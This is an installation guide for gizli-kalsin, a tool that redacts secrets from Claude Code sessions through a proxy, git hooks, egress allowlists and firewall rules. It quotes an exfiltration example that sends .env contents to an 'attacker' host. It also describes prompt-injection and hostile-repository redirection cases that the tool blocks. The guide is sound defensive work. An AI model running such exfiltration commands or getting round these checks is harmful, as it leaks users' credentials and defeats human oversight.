# Installing and running gizli-kalsin

[← README](../README.md) · How the pieces fit: [HOW-IT-WORKS.md](HOW-IT-WORKS.md)

## Step-by-step: running it on your projects

### Part A: one-time setup

**A1. Get it and run the tests**
```bash
git clone <this repo> ~/tools/gizli-kalsin     # or unzip it there
cd ~/tools/gizli-kalsin
python3 -m venv .venv && . .venv/bin/activate
pip install -r requirements-dev.txt
python -m pytest -q                              # expect: all tests pass
```

**A2. Tell it about your company.** Edit `config/gizli-kalsin.yaml`:
```yaml
detectors:
  extra_internal_domains: [.acme.com.tr, .acme.internal]   # your domains: hidden everywhere
  allow_users: [ubuntu, node]                               # system users that may stay readable
  # names_file: ~/.config/gizli-kalsin/names.txt           # customer/employee names, one per line
  custom:
    - pattern: '\bSIP-[0-9]{8}\b'                           # e.g. your order-number format
      class: CUSTOM
egress:
  enabled: true                                             # recommended, see A4
  allow: [registry.npmjs.org, pypi.org, files.pythonhosted.org, repo.maven.apache.org]
```
`extra_internal_domains` matters most: hostnames under your domains are then hidden wherever they appear, not just under host-like keys. Managed cloud database hostnames (`*.rds.amazonaws.com`, `*.database.windows.net`, `*.mongodb.net`, …) are hidden by default.

**A3. Install it isolated (recommended).** gizli-kalsin then runs as a separate account, and the vault key, the vault and the local CA key are readable only by that account. Nothing Claude runs as you can dump the key and decrypt the vault.

*Linux* (systemd), proxy mode, so Remote Control works:
```bash
sudo scripts/linux/install-system.sh            # or: sudo CORP_PROXY=http://proxy.corp:8080 scripts/linux/install-system.sh
```
This copies the code to `/opt/gizli-kalsin` (root-owned, so Claude can't edit the hooks or config). It creates the `gizli-kalsin` system user and runs the service as that user, with its state in `/var/lib/gizli-kalsin` (mode 0700). It puts the public CA and the hook secret in `/etc/gizli-kalsin`, and applies the Claude Code settings for you. Config changes: edit `/etc/gizli-kalsin/gizli-kalsin.yaml`, then `sudo systemctl restart gizli-kalsin`.

*Windows:* see [Windows 11](#windows-11-including-a-windows-vm) below; `install.ps1` is isolated by default.

*Per-user (weaker, e.g. macOS):* run `python -m gizli_kalsin proxy -c config/gizli-kalsin.yaml` (or `serve` for gateway mode) as yourself, e.g. from a systemd user unit or launchd, then run `python scripts/render_settings.py --mode proxy --apply`. Everything works, but the key sits in your profile. `doctor` warns about this.

**A4. Put a network boundary around Claude's shell.** This is what stops `curl https://attacker/?d=$(cat .env)`, `git push` to someone else's repo, and direct database connections.
- *Linux/macOS/WSL2:* the Claude Code Bash sandbox is on in the rendered settings. On Linux, install its dependencies: `sudo apt-get install bubblewrap socat`. Its default domain allowlist has package registries only, not `github.com`, because github.com accepts pushes. Add what your builds need.
- *Proxy mode, any OS:* set `egress.enabled: true` (A2). Claude's shell inherits `HTTPS_PROXY` from the settings, so anything going through the proxy can then reach only Anthropic and the allowlisted hosts. Refusals are logged as `egress_denied`.
- *Windows:* the firewall script (Windows step 5) blocks direct connections that skip the proxy.

**A5. Optional, strongest on a host: managed settings**
```bash
python scripts/render_settings.py --mode proxy --managed > /tmp/managed-settings.json
sudo install -m 644 /tmp/managed-settings.json /etc/claude-code/managed-settings.json
```
This pins the proxy or gateway settings so no project or user file can override them. It also adds `allowManagedHooksOnly`, `allowManagedPermissionRulesOnly` and `allowManagedDomainsOnly`.

### Part B: for each project

**B0. Check the setup:** `cd ~/work/orders-api && /opt/gizli-kalsin/.venv/bin/python -m gizli_kalsin doctor -c /etc/gizli-kalsin/gizli-kalsin.yaml` (per-user install: `python -m gizli_kalsin doctor`). Run it from the project folder, as yourself and not elevated. Fix every FAIL; each line has a hint. It checks the key isolation, the hook interpreter, this project's `.claude/settings*.json`, telemetry, the proxy or gateway with its NO_PROXY, the CA, your existing proxy, and TLS to Anthropic.

**B1. Audit what will be hidden**
```bash
python -m gizli_kalsin audit ~/work/orders-api
```
The audit shows:
- counts per class
- the files with the most substitutions
- how many git names/emails would be hidden
- a **review** list: sensitive-sounding keys whose value was left as-is. These are usually references like `${VAR}` or `existingSecret: name`. Values are never printed.

**B2. Spot-check exactly what the model would see**
```bash
python -m gizli_kalsin scan ~/work/orders-api/.env ~/work/orders-api/charts/values.yaml
```
If something real is still visible, add a domain, a custom pattern or a names-file entry (A2), then re-run until it's clean.

**B3. Install the git hooks**, which stop placeholders from reaching a commit or commit message (binary files and `++…` lines included). Claude can't skip them: `--no-verify`, `-n` and `core.hooksPath` are blocked in its shell.
```bash
scripts/install-git-hook.sh ~/work/orders-api
```

**B4. Work normally**
```bash
cd ~/work/orders-api && claude
```
Type real values in your prompts; you'll see real values in replies.

**B5. Check it's doing its job** (first session only)
- Ask Claude *"show me the database password in .env"*. You see the real value, and the audit log shows a `SECRET` count for that request.
- Ask Claude *"run psql against the database"*. It must be blocked.
- Stop gizli-kalsin and send a prompt. It must be refused with "Prompt NOT sent". Then start it again.
- Run `/hooks` and check that both gizli-kalsin hooks are listed.

### Daily use notes
- If the git hook flags a placeholder in a file, Claude probably wrote it through the shell. Ask it to use Edit/Write instead, which restore real values.
- A shell command blocked because of a secret is working as designed. Have the command read the value from `.env` or an env var.
- **A repository's own `.claude/settings.json` may not set routing or interpreter env vars, hooks, `apiKeyHelper` or `disableAllHooks`.** The prompt hook refuses to send while it does, because that is exactly how a hostile repo would redirect your session. Move what you need into your user settings.
- To keep the same tokens on another machine, copy the key and `vault.bin` from the state folder. Otherwise a fresh vault is fine.
- **A message from your phone had no effect?** Two local traces tell you where it stopped. The audit log records `downlink` lines when something arrives from the phone (type names and sizes only, never content). The hook keeps its own log of every prompt it sent or BLOCKED, with the reason, because a blocked prompt only shows a message in the VM's terminal, not on the phone: `%LOCALAPPDATA%\gizli-kalsin\hook.log` on Windows, `~/.local/state/gizli-kalsin/hook.log` elsewhere. Neither contains the prompt itself.
- **"Waiting for API response · will retry in … · check your network"** appears when Claude Code gets no bytes for 20 s. `doctor` shows a `reply streaming` line. If replies "arrived whole (Content-Length)", something between gizli-kalsin and Anthropic (a proxy or a security scanner) holds each reply until the model has finished, so a long answer stays silent and then lands all at once. Versions before 2026-11-23v also forwarded that Content-Length after restoring tokens had changed the body's size, which left the connection hanging after a reply that had already arrived. That is fixed: gizli-kalsin now re-sends such replies chunked (`FAKE_CONTENT_LENGTH=1 tests/e2e/run_proxy.sh` reproduces the case). Proxy-mode settings also set `CLAUDE_STREAM_FIRST_BYTE_TIMEOUT_MS=600000` and `API_TIMEOUT_MS=900000` (Claude Code 2.1.242 or later), so a long held reply is waited for instead of being aborted and retried.

---

## Windows 11 (including a Windows VM)

Pick one of two paths.

**Path 1: WSL2 inside the VM (preferred, if it works).** Run Claude Code, gizli-kalsin and your repos inside a WSL2 Ubuntu distribution, and follow Part A/B above unchanged. You keep every layer, including the Bash sandbox. WSL2 inside a VM needs *nested virtualization* enabled on the hypervisor:
- Hyper-V host: `Set-VMProcessor -VMName <vm> -ExposeVirtualizationExtensions $true` while the VM is off
- VMware: "Virtualize Intel VT-x/EPT or AMD-V/RVI"
- Cloud VMs: only on instance types that support it

If `wsl --install` fails with a virtualization error, use Path 2.

**Path 2: native Windows.** Everything works except the Claude Code Bash sandbox, which doesn't run on native Windows. The renderer leaves it out, because `failIfUnavailable` would otherwise stop Claude Code from starting. **Windows Firewall and the egress allowlist** replace the sandbox's network layer. Recent Claude Code versions use a PowerShell tool on Windows; the command checks understand PowerShell, cmd and Git Bash.

### Path 2, step by step (one-time, ≈20 min)

1. **Prerequisites:** Python 3.10+ from python.org and Git for Windows. Put the repo at a path without spaces, e.g. `C:\gizli-kalsin`. Tune `config\gizli-kalsin.yaml` (A2) *before* installing.
2. **Install (elevated PowerShell).** Proxy mode is the default, so Remote Control keeps working:
   ```powershell
   cd C:\gizli-kalsin
   powershell -ExecutionPolicy Bypass -File scripts\windows\install.ps1 -ApplySettings              # isolated, proxy mode
   powershell -ExecutionPolicy Bypass -File scripts\windows\install.ps1 -ApplySettings -Mode gateway
   powershell -ExecutionPolicy Bypass -File scripts\windows\install.ps1 -ApplySettings -PerUser     # weaker, no elevation
   ```
   The isolated install does the following:
   - Creates `.venv` and runs the tests.
   - Detects your existing proxy *as you* and writes it into the config, because the SYSTEM account can't see your user proxy settings.
   - Registers a Scheduled Task `gizli-kalsin` that runs as **SYSTEM** at startup, with its state in `C:\ProgramData\gizli-kalsin\state` (SYSTEM and Administrators only).
   - Exports only the public CA to `C:\ProgramData\gizli-kalsin\public\ca.pem`, next to the hook secret.
   - Makes `C:\gizli-kalsin` read-only for Users, so Claude can't edit the hooks or code.
   - Writes your Claude Code settings. The hooks run as `"C:/gizli-kalsin/.venv/Scripts/python.exe" -I …`: an absolute interpreter, with `-I` so a repo can't hijack them with `PYTHONPATH`.

   Health check: `Invoke-RestMethod http://gizli-kalsin.invalid/healthz -Proxy http://127.0.0.1:8788`.
3. **Never run Claude Code itself in an elevated ("Run as administrator") terminal.** An elevated process can read the state folder; your normal un-elevated terminal can't. `doctor` checks this.
4. **Config changes later** (elevated): edit `config\gizli-kalsin.yaml`, re-run `install.ps1`, which regenerates the state config, and restart the task: `Stop-ScheduledTask gizli-kalsin; Start-ScheduledTask gizli-kalsin`.
5. **Network layer (elevated)**:
   ```powershell
   powershell -ExecutionPolicy Bypass -File scripts\windows\firewall-block-db.ps1 -BlockClaudeDirect -RegisterRefreshTask
   # only on a machine that is NOT domain-joined: add -Strict -ProxyPorts 8080 (your proxy's port)
   ```
   Run it **after** installing Claude Code, because it looks for `claude.exe`, including WinGet installs. On a **domain-joined company VM, leave out `-Strict`**: it also blocks Kerberos, LDAP and SMB, which breaks domain logon, group policy, file shares and agents that report to their server. There, ask IT for the equivalent at the network level.
   This does three things:
   - Blocks database ports outbound for the whole VM.
   - With `-Strict`, allows only DNS, NTP, HTTP(S) and your proxy ports out.
   - With `-BlockClaudeDirect`, lets `claude.exe` reach nothing but loopback (gizli-kalsin), re-applied at every logon.

   Child processes Claude starts (`curl.exe`, `python.exe`, `git.exe`) can still make direct HTTPS connections. With `-Strict` and the egress allowlist they're limited to what goes through the proxy, but a process that ignores `HTTPS_PROXY` can still reach any host on 443. **The only complete answer on native Windows is hypervisor-level filtering:** give the VM's virtual network (vSwitch, NSG, security group) no route to your database subnets, and allow outbound traffic only to your corporate proxy. Nothing inside the VM can undo that.
6. **Optional lock-down** (elevated): render `--managed` settings (A5) and copy them to `C:\Program Files\ClaudeCode\managed-settings.json`.

**Troubleshooting: "Access denied" / "Erişim engellendi" when Python starts.** Either the folder lock or your endpoint protection is blocking `.venv\Scripts\python.exe`. `install.ps1` now locks the folder last, checks that Python still starts, and restores the permissions if it doesn't. To find out which one it is (elevated):
```powershell
icacls D:\gizli-kalsin\.venv\Scripts\python.exe               # who may run it
& D:\gizli-kalsin\.venv\Scripts\python.exe -c "print('ok')"     # elevated
icacls D:\gizli-kalsin /reset /T /Q                              # undo the lock, then try again
```
- If it runs after `/reset`, it was the lock. Re-install with `-NoLock` and protect the folder another way, for example by asking IT to allow writes only for admins.
- If it still fails, check the endpoint protection log (Trend Micro: Security Agent → Logs) for a blocked `python.exe`, and ask IT for an exclusion for that path.

Then run `doctor` **as you, not elevated**. Its `hook runs as you` line runs the real hook command. If that line fails, Claude Code would treat the hook as a non-blocking error, which means the hooks are off.

**Per project (Windows):** the same as Part B, with these commands:
- Check: `C:\gizli-kalsin\.venv\Scripts\python.exe -m gizli_kalsin doctor -c C:\gizli-kalsin\config\gizli-kalsin.yaml`, run from the project folder and not elevated.
- Audit: `C:\gizli-kalsin\.venv\Scripts\python.exe -m gizli_kalsin audit C:\work\orders-api`
- Git hooks: `powershell -ExecutionPolicy Bypass -File scripts\windows\install-git-hook.ps1 C:\work\orders-api`

**Windows-specific notes**
- **Windows integrated authentication (SQL Server with `-E` / `Trusted_Connection` / SSPI) needs no password at all**, so redacting secrets can't protect you there. That's why the command checks cover `sqlcmd -E`, `Invoke-Sqlcmd`, .NET/ODBC/OLE DB connections, integrated-auth connection strings and encoded PowerShell. It's also why the network layer matters most on a domain-joined VM. If you can, run Claude Code under a local account that has no database logins.
- **Windows Firewall doesn't filter loopback.** Don't run a database inside the same VM.
- **Also hidden on Windows:** `C:\Users\<name>`, `C:/Users/<name>`, `/c/Users/<name>` and `DOMAIN\user`. Built-ins like `NT AUTHORITY\SYSTEM` stay readable. CRLF files and Windows credential stores (`cmdkey`, `Get-StoredCredential`, DPAPI) are covered too.
- **Proxy credentials:** with the isolated install, `CORP_PROXY_AUTH` must be a *machine* environment variable, because the SYSTEM task doesn't see user variables.
- **Tested on Windows:** policy, CRLF, paths, the settings render and hook input are unit-tested. The PowerShell scripts of build 2026-12-03a, including the isolated install and the firewall rules, ran on one Windows 11 VM behind a TLS-inspecting proxy (the author's). This build (2026-12-08a) changed them for the rename and the upgrade from redact-guard, and has not run on Windows yet. On your first session, run `doctor`, the B5 checks and `/hooks`.

---

## Remote Control (phone / claude.ai/code): use proxy mode

Remote Control is turned off whenever `ANTHROPIC_BASE_URL` points anywhere but `api.anthropic.com`, so **gateway mode can't have it**. **Proxy mode** gets around it without disabling anything:

```
 Claude Code ──(HTTPS_PROXY, trusts local CA)──► gizli-kalsin proxy ──► api.anthropic.com
   │  thinks it talks to api.anthropic.com           │ decrypts ONLY Anthropic/Claude hosts
   │  → Remote Control stays available                │ • /v1/messages: same redaction + restore as gateway mode
   │                                                  │ • Remote Control session sync (WebSocket NDJSON, SSE+POST, forms): redacted
   │                                                  │ • auth/OAuth: untouched · other hosts: tunnel (or egress allowlist)
   ▼
 your phone sees placeholders, never real values
```

**Why it's needed:** while Remote Control is connected, Claude Code mirrors the session to Anthropic, and the transcript is stored there so your phone can show it. That mirror is built from your **local** session, which holds real values: your cwd, Claude's restored replies, tool inputs, command output. Proxy mode redacts that upload too:
- **What gets redacted:** every string goes through all detectors, plus an exact match on every value the vault has ever seen. A JSON key also counts as context: `{"token": "…"}` is a secret even with no `token=` in sight.
- **What's kept:** ids, enums, timestamps and tool names under protocol keys, so the phone app can still pair tool calls with results. A person's name under `"name"`, or an email under `"user_id"`, is still redacted.
- **What's refused:** anything that can't be inspected, and any frame where a known value survives. Error messages and the audit log never quote content.

**Setup:** the isolated installers do it, and so does `install.ps1`. Per-user:
```bash
python -m gizli_kalsin proxy --init -c config/gizli-kalsin.yaml     # creates the local CA, prints its path
python -m gizli_kalsin proxy -c config/gizli-kalsin.yaml
python scripts/render_settings.py --mode proxy --apply              # HTTPS_PROXY + NODE_EXTRA_CA_CERTS, no base URL
```

**Then use it as normal:** run `claude`, then `/remote-control` (or `claude --remote-control`), and open the session in the Claude app.

**What you'll see:**
- **Terminal:** real values, as before.
- **Phone:** placeholders like `RDX_HOST_…` and `RDX_SECRET_…` for anything sensitive; ordinary text is unchanged. Usernames with a digit, `.` or `_` are replaced everywhere; plain-word usernames, which are often also database or schema names, are hidden only where the context says they're a username, the same as for the model, and never inside a host name or path.
- **Typing on the phone:** what you type goes through Anthropic before it reaches your machine, so don't type secrets there. Refer to things by name ("the db password in .env"), or copy a placeholder from the phone screen. Both work.

**What keeps it from being bypassed:**
- **Settings:** the proxy and CA are pinned in both spellings (`https_proxy` wins in Claude Code), and `NO_PROXY` covers only loopback (plus hosts you add with `--no-proxy-extra`). `--managed` makes them non-overridable.
- **Prompt hook:** sends a fresh nonce to wherever Claude Code's traffic will actually go, and requires an HMAC proof that only your gizli-kalsin can produce. The secret is read from a fixed local path, never from env. So a look-alike endpoint that a hostile repo points you at fails, even if it answers `{"ok": true}`. The hook also refuses to send when:
  - `NO_PROXY` holds `*`, an IP range, or anything that covers an Anthropic host, normalised the way Node does (ports, trailing dots, `*.` and case stripped)
  - `ANTHROPIC_BASE_URL` is set
  - the CA is missing
  - `NODE_TLS_REJECT_UNAUTHORIZED=0` is set
  - OTEL prompt logging is on
  - the project's settings try to re-route traffic
- **Windows Firewall:** `-BlockClaudeDirect` blocks `claude.exe` from everything but loopback.
- **Telemetry:** off (`DISABLE_TELEMETRY`, `DISABLE_ERROR_REPORTING`, `OTEL_LOG_USER_PROMPTS=0`), and Datadog/Sentry hosts are refused at the proxy. Remote Control stays available with `DISABLE_TELEMETRY` set (Claude Code v2.1.283+), unless your organization requires Trusted Devices.

**Requirements:** a claude.ai login (Pro, Max, Team or Enterprise; Remote Control doesn't work with API keys), and Claude Code v2.1.51 or later.

**Status, honestly:**
- Proxy mode is tested end to end with the real Claude Code CLI (`tests/e2e/run_proxy.sh`), including the egress allowlist refusing a prompt-injected `curl … @.env`.
- The Remote Control upload redaction is unit-tested against frames shaped like the published protocol research, plus the reviewer's attack frames.
- It was **not** tested against the live Remote Control service, because that needs a claude.ai login the build environment didn't have.

**First-run check:** start `/remote-control`, then look for `uplink` events and no `refused` in the audit log. On the phone, confirm you see placeholders where your real hosts and paths would be. If Remote Control won't connect and the log shows `uplink_refused`, an upload type wasn't inspectable; report the path. `GIZLI_KALSIN_UNINSPECTABLE=pass` only lets *binary* bodies through, never text that failed to parse.

**Other remote options** that need none of this: Remote Desktop into the VM (the session survives disconnects), or SSH and `claude --continue`.

---

## Your existing proxy (corporate / system proxy)

**gizli-kalsin sits in front of it; it doesn't replace it.**

```
Claude Code ──► gizli-kalsin (redacts) ──► your existing proxy ──► internet / api.anthropic.com
Everything else on the PC ─────────────────► your existing proxy (unchanged)
```

Only Claude Code is pointed at gizli-kalsin, through its own settings. Your browser, npm, git and other programs keep using the existing proxy exactly as before. A side effect: your corporate proxy and its logs only ever see redacted traffic from Claude Code. In gateway mode this relies on `NO_PROXY` covering loopback, which the settings set and the prompt hook and `doctor` check.

**Detection** (`corporate_proxy.url: auto`, the default), in order:
1. `HTTPS_PROXY` / `HTTP_PROXY` in gizli-kalsin's own environment (its own address is ignored).
2. The Windows system proxy (Settings → Network → Proxy, including its bypass list).

The isolated installers run this detection as you at install time and write the result into the service config. You can also set it explicitly: `url: http://proxy.corp:8080`, or `none` for a direct connection.

**TLS-inspecting proxies** (Zscaler, Netskope, Palo Alto, Fortinet, …) re-sign traffic with a company CA. `corporate_proxy.ca: system` (the default) trusts the OS certificate store plus Mozilla's bundle, so a CA that IT installed on the machine just works. If it isn't in the store, export it to a PEM file and set `ca: C:/path/corp-ca.pem`. This was tested by chaining behind a TLS-inspecting proxy, both simulated (`tests/e2e/run_chain.sh`) and real.

**Special cases:**
- **Proxy needs a username/password (Basic):** put `user:password` in an environment variable and set `corporate_proxy.auth_env: CORP_PROXY_AUTH`.
- **NTLM / Kerberos proxy, or a PAC script:** run a helper that does it, such as [px](https://github.com/genotrance/px), and chain: `corporate_proxy.url: http://127.0.0.1:3128`. `doctor` warns when it sees a PAC script.
- **Programs Claude starts, and your internal hosts:** Claude Code's settings make every program Claude runs use gizli-kalsin as its proxy, if that program reads `HTTPS_PROXY`. Node, Python, Go, curl, git and .NET Core do; Java, Maven, Gradle and Windows PowerShell 5.1's web commands don't. So internal calls still go direct, the renderer copies your **Windows proxy bypass list** into `NO_PROXY`, translated for those tools (`*.corp.example` → `.corp.example`, `10.20.*` → `10.20.0.0/16`). Internal hosts are then reached exactly as before, and only internet traffic goes through gizli-kalsin to your corporate proxy. Add more with `--no-proxy-extra host1,.domain2`, or skip the copy with `--no-system-bypass`. Anthropic hosts, `*` and public IP ranges are refused, both there and by the prompt hook.

---

## Container mode (strongest)

```bash
export ANTHROPIC_API_KEY=sk-ant-...        # lives only in the gateway container
PROJECT_DIR=~/work/app docker compose -f container/docker-compose.yml up -d gateway
PROJECT_DIR=~/work/app docker compose -f container/docker-compose.yml run --rm dev
```

- `dev` runs Claude Code on an **internal-only** network whose only neighbour is `gateway`.
- `gateway` forwards model traffic (redacted) and offers an HTTPS CONNECT allowlist for package registries. It always refuses `api.anthropic.com`, so the redacting path is the only way to reach the model.
- The vault and key live in the `guard-state` volume, which is never mounted into `dev`. Only the hook secret is shared, read-only.
- The API key never enters `dev`: Claude Code gets a dummy token and the gateway swaps in the real one.
- Managed settings and the placeholder note are baked into the image.

To use your claude.ai login instead of an API key, remove `api_key_env` / `ANTHROPIC_API_KEY`, log in inside `dev`, and add the Anthropic auth hosts from the gateway's `egress_denied` lines to `egress.allow`. *These container files haven't been built or run; there was no Docker daemon in the build environment. Treat them as a starting point.*
